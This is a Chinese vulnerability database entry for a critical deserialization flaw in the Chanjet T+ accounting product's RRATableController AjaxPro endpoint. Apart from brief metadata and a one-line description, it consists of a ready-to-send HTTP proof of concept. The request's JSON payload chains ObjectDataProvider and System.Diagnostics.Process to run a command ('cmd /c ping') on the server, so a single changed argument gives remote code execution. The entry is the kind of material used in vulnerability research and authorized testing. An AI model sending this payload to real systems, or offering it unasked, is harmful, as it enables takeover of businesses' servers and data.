---
title: 畅捷通T+ Ufida.T.DI.UIP.RRA.RRATableController存在反序列化漏洞
cve: ''
severity: 严重
type: 反序列化漏洞
vendor: 用友
product: 畅捷通T+
published: '2024-03-15'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/b45df8da-d077-49fb-9b4e-8fb6384e7073
biupoc_url: https://poc.biu.life/ti/PWDdVdHJpyNFKINa6ebgWh8VlXV4i5gN7DWU5fAn5Dwl3DBD90WneQET2ClNgxcQZyisGbbcgWSlEpiBBiwF8fo-e0sDvpAspdTzwLUSrom9cr24KqCTvOrGRtHHF6gaWw
references:
- https://stack.chaitin.com/vuldb/detail/b45df8da-d077-49fb-9b4e-8fb6384e7073
---

# 畅捷通T+ Ufida.T.DI.UIP.RRA.RRATableController存在反序列化漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/PWDdVdHJpyNFKINa6ebgWh8VlXV4i5gN7DWU5fAn5Dwl3DBD90WneQET2ClNgxcQZyisGbbcgWSlEpiBBiwF8fo-e0sDvpAspdTzwLUSrom9cr24KqCTvOrGRtHHF6gaWw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：反序列化漏洞
- **影响产品**：畅捷通T+
- **收录日期**：2024-03-15
- **PoC 状态**：Public

## 描述

畅捷通T+ Ufida.T.DI.UIP.RRA.RRATableController存在反序列化漏洞。

## PoC

```http
POST /tplus/ajaxpro/Ufida.T.DI.UIP.RRA.RRATableController,Ufida.T.DI.UIP.ashx?method=GetStoreWarehouseByStore HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36
Accept-Encoding: gzip, deflate
Accept: */*
Connection: keep-alive
X-Ajaxpro-Method: GetStoreWarehouseByStore
Content-Type: text/plain
Content-Length: 553

{
 "storeID":{
  "__type":"System.Windows.Data.ObjectDataProvider, PresentationFramework, Version=4.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35",
  "MethodName":"Start",
  "ObjectInstance":{
   "__type":"System.Diagnostics.Process, System, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089",
   "StartInfo":{
    "__type":"System.Diagnostics.ProcessStartInfo, System, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089",
    "FileName":"cmd",
    "Arguments":"/c ping -n 3 x"
   }
  }
 }
}
```

独立文件：[`pocs/2024/2024_畅捷通t-ufida-t-di-uip-rra-rratablecontroller存在反序列化漏洞.http`](../../pocs/2024/2024_畅捷通t-ufida-t-di-uip-rra-rratablecontroller存在反序列化漏洞.http)


## 参考链接

- https://stack.chaitin.com/vuldb/detail/b45df8da-d077-49fb-9b4e-8fb6384e7073
